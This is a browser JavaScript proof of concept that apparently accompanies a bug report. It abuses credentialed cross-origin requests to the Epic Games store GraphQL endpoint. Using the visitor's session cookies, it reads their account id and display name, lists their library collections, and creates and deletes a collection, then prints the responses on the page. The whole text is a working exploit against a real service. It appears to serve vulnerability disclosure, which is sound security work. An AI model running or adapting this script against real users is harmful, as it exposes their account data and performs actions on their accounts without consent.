(async () => {
  const out = [];
  const log = (t) => {
    out.push(t);
    let pre = document.getElementById('cors-out');
    if (!pre) {
      pre = document.createElement('pre');
      pre.id = 'cors-out';
      pre.style.cssText = 'white-space:pre-wrap;word-break:break-all;font:14px monospace;padding:12px;margin:0;background:#fff;color:#000';
      (document.body || document.documentElement).appendChild(pre);
    }
    pre.textContent = out.join('\n');
  };
  log('script running on: ' + location.origin);
  const gql = async (label, query, variables) => {
    try {
      const r = await fetch('https://store.epicgames.com/graphql', {
        method: 'POST',
        credentials: 'include',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ query: query, variables: variables || {} })
      });
      const body = await r.text();
      log('\n[' + label + '] response.type: ' + r.type + ', HTTP ' + r.status + '\n' + body);
      return body;
    } catch (e) {
      log('\n[' + label + '] FETCH ERROR: ' + e);
      return '';
    }
  };
  const me = await gql('myAccount', 'query getAccountId{Account{myAccount{id displayName}}}');
  let accountId = null;
  try { accountId = JSON.parse(me).data.Account.myAccount.id; } catch (e) {}
  if (!accountId) { log('no account id, stopping'); return; }
  const LIST = 'query getCollections($accountId: String!){Library{collection{collections(accountId:$accountId){name collectionId libraryItemContentVersion}}}}';
  await gql('collections before', LIST, { accountId: accountId });
  const CREATE = 'mutation createCollection($accountId: String!, $name: String!){Library{collection{create(accountId:$accountId, name:$name){status data{collectionId name libraryItemContentVersion}}}}}';
  const created = await gql('createCollection', CREATE, { accountId: accountId, name: 'buggy-esc144-browser-poc' });
  let cid = null;
  try { cid = JSON.parse(created).data.Library.collection.create.data.collectionId; } catch (e) {}
  await gql('collections after create', LIST, { accountId: accountId });
  if (cid) {
    const REMOVE = 'mutation removeCollection($accountId: String!, $collectionId: String!){Library{collection{remove(accountId:$accountId, collectionId:$collectionId){data status}}}}';
    await gql('removeCollection', REMOVE, { accountId: accountId, collectionId: cid });
    await gql('collections after remove', LIST, { accountId: accountId });
  }
  log('\ndocument.domain: ' + document.domain);
})();
